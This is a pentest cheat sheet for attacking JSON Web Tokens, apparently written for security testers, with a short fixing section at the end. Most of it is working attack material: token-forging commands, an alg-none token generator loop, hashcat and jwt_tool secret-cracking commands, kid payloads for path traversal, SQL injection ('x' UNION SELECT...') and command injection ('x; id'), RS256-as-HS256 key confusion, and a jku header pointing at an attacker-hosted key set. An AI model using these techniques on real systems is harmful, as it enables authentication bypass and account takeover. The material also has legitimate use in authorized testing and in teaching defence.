---
title: JSON Web Tokens — Reference
brand: J<span>WT</span>
tagline: JWT reference · by what the header says
sub: A token is only as good as the code that checks it
---
A practical reference for attacking **JSON Web Tokens**. It is organised by what you see in the
header of the token and by what the server answers when you send it a broken one. Use only on
systems you are authorized to test.

# Anatomy

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9 . eyJzdWIiOiJtZSIsInJvbGUiOiJtZW1iZXIifQ . 3q2-7w...
header: {"alg":"HS256","typ":"JWT"}    claims: {"sub":"me","role":"member"}    signature
```

Three base64url parts joined by dots. The signature covers the first two parts exactly as they
are written. Five parts means the token is encrypted (JWE), which is another story.

```
T='eyJ...'                                             # your token
cut -d. -f1 <<<"$T" | base64 -d 2>/dev/null; echo      # header (add = signs if base64 complains)
cut -d. -f2 <<<"$T" | base64 -d 2>/dev/null; echo      # claims
python3 forge.py read "$T"
```

| `alg` | Signed with | Attacked through |
|---|---|---|
| `HS256`, `HS384`, `HS512` | one shared secret | a guessable secret, an empty one, a secret in a file |
| `RS256`, `PS256` | RSA: private key signs, public key checks | confusion with HS256, `jwk`, `jku`, `x5c`, a leaked key |
| `ES256`, `EdDSA` | elliptic curves | library bugs, confusion |
| `none` | nothing | being accepted at all |

Where tokens travel: `Authorization: Bearer`, a cookie, a hidden field, a query string, a
WebSocket message. If two are accepted, the server sometimes checks one and reads the other.

# Workflow

```
1. Read the token. What does the header say? Which claims decide what you may do?
2. Two minutes with no key at all: old signature, no signature, alg none.
3. Provoke the errors: a truncated token, a wrong signature, an unknown alg. The messages name
   the library and tell you which check failed.
4. Follow the header: HS256 -> guess the secret. RS256 -> find the public key. kid, jwk, jku ->
   the key is chosen by the token, so choose it.
5. Cannot sign anything? Look for something that signs for you, and for a place that accepts it.
6. Once you can sign: change role, sub, id, scope, and the expiry.
```

# What the answer says

| Message | Meaning |
|---|---|
| `Wrong number of segments`, `Not enough segments`, `jwt malformed` | It is being parsed as a JWT. Good. |
| `Signature verification failed`, `invalid signature` | The signature is checked, with the key and algorithm you expected |
| `Algorithm not allowed`, `invalid algorithm` | There is a list of algorithms and yours is not on it |
| `"kid" empty`, `unable to lookup correct key` | The key is chosen from the `kid` |
| `Expired token`, `jwt expired` | **The signature was good.** Most libraries check it before the date |
| A database or file error | Your header reached a query or a path |
| No error and your own data | The claim you changed is not the one that matters |

# With no key

## The signature is not checked {#the-signature-is-not-checked}

The code calls `decode()` where it should call `verify()`. It happens in every language.

```
python3 forge.py hs256 '{"sub":"me","role":"staff"}' --key anything
```

Or by hand: change the claims, re-encode the second part, keep the old third part. Try it on
every route that takes the token: `/api/me` verifying says nothing about `/api/v1/orders`.

## alg: none {#alg-none}

```
python3 forge.py none '{"sub":"me","role":"staff"}'                     # eyJ...eyJ...   (ends in a dot)
python3 forge.py none CLAIMS --alg-name None       # and NONE, nOnE
```

| Accepted | Behind it |
|---|---|
| `none` | the library allows unsecured tokens, or the key reached it empty |
| only `None`, `NONE`, `nOnE` | a hand-written filter looks for `none` in lower case, in front of a library that does not care |
| `none` with any signature | only "is there a third part" is checked |
| the token without its last dot | some parsers prefer it that way: try both |

```
b() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }
for a in none None NONE nOnE; do echo "$(printf '{"alg":"%s","typ":"JWT"}' $a | b).$(printf '{"sub":"me","role":"staff"}' | b)."; done
```

With jwt_tool: `-X a` (alg none), `-X n` (null signature), `-X b` (blank secret).

# HS256

## A weak secret {#a-weak-secret}

A valid token is all it takes to test guesses offline, as fast as your machine can hash.

```
hashcat -a 0 -m 16500 token.txt /usr/share/wordlists/rockyou.txt
john token.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
python3 jwt_tool.py "$T" -C -d /usr/share/wordlists/rockyou.txt
```

Lists worth trying before rockyou: `jwt.secrets.list` (wallarm), the name of the product, the
default in its documentation (`your-256-bit-secret`, `secret`, `changeme`).

```
python3 forge.py hs256 '{"sub":"me","role":"staff"}' --key THE_SECRET
```

Also try the empty secret: a server whose secret variable is not set signs with nothing.

# The key is chosen by the token

## The kid {#the-kid}

`kid` is the key id. What matters is what the server does with it.

| The kid is used as | Send | Sign with |
|---|---|---|
| a file name | `../../../../../../dev/null` | an empty secret |
| a file name | a file you can read or know: `/proc/sys/kernel/randomize_va_space` (`2\n`), a public CSS file | the exact bytes of that file |
| a value in a SQL query | `x' UNION SELECT 'zqx'-- -` | `zqx` |
| an argument of a command | `x; id` and friends | (command injection, not signing) |

```
python3 forge.py hs256 CLAIMS --key '' --header '{"kid":"../../../../../../dev/null"}'
python3 forge.py hs256 CLAIMS --key zqx --header "{\"kid\":\"x' UNION SELECT 'zqx'-- -\"}"
```

A quote in the kid that produces a database error confirms the injection. You are not reading
the database: you make the query return a key you already hold.

## RS256 checked as HS256 {#rs256-checked-as-hs256}

A server that accepts both families and calls one `verify(token, key)` with its **public** key
will, for a token that says HS256, compute an HMAC with that public key as the secret. The
public key is public.

```
curl -s http://TARGET/public.pem -o pub.pem          # or /.well-known/jwks.json, /jwks, the TLS certificate
python3 forge.py hs256 '{"sub":"me","role":"staff"}' --keyfile pub.pem
```

The bytes must be exactly the ones the server holds: same line breaks, same final newline. If
it fails, try without the last newline, and with the key in the other PEM format
(`BEGIN RSA PUBLIC KEY`): `openssl rsa -pubin -in pub.pem -RSAPublicKey_out`. With only a JWKS,
rebuild the PEM from `n` and `e` first. No public key anywhere? Two tokens are enough to
compute it (`rsa_sign2n`).

## Your own key {#your-own-key}

If the header can say which key checks the token, sign with yours.

```
openssl genrsa -out mine.pem 2048
python3 forge.py rs256 CLAIMS --pem mine.pem --jwk                       # the public key inside the token
python3 forge.py jwks --pem mine.pem --kid mine > jwks.json              # host this file somewhere
python3 forge.py rs256 CLAIMS --pem mine.pem --header '{"kid":"mine","jku":"http://ATTACKER/jwks.json"}'
```

| Header | The server | Try |
|---|---|---|
| `jwk` | checks with the key embedded in the token | embed yours |
| `jku` | downloads a key set from that address | your server. If the address is filtered: an open redirect on the allowed host, `allowed.host@attacker`, a path on the allowed host that you can write |
| `x5c` | trusts the certificate in the token | a self-signed certificate |
| `x5u` | downloads a certificate | your server |
| `iss` that is a URL | looks up the keys of the issuer | your issuer, with `/.well-known/openid-configuration` |

Even without those fields in the original token, add them: it costs one request.

# With a perfect verifier

## A token that is valid somewhere else {#a-token-that-is-valid-somewhere-else}

When the signature, the algorithm and the key are all checked correctly, what is left is
whether **this** token was meant for **this** place.

```
- Another service signs with the same key (same kid, same JWKS). Does it put something you
  control into a claim this service reads? A display name, a title, a role, an email.
- Does anybody check aud and iss? A token for the fan club is not a token for backstage.
- A token from the test environment, from another tenant, from before your role was removed.
- A token for one purpose (password reset, email confirmation) accepted as a session.
```

Compare the `kid` and the `iss` of every token the application ever gives you.

## Once you can sign

```
role, roles, scope, admin, is_admin, group      what you are
sub, user, uid, id, email, username             who you are: try 1, 0, admin, another user's id
exp, nbf, iat                                   move the expiry forward; remove exp altogether
```

Claims also end up in queries, file paths and templates. A claim is input like any other.

# Reporting and fixing

- Say which check was missing, with the forged token and the request that it opened.
- One algorithm, set in the code and never read from the token. One key, pinned or taken from
  a fixed, trusted key set. Ignore `jwk`, `jku`, `x5c` and `x5u`.
- Treat `kid` as input: an allow list of ids, never a path or a query.
- Secrets for HMAC: 32 random bytes, not a word.
- Check `iss`, `aud` and `exp` on every token, and give each service its own key.
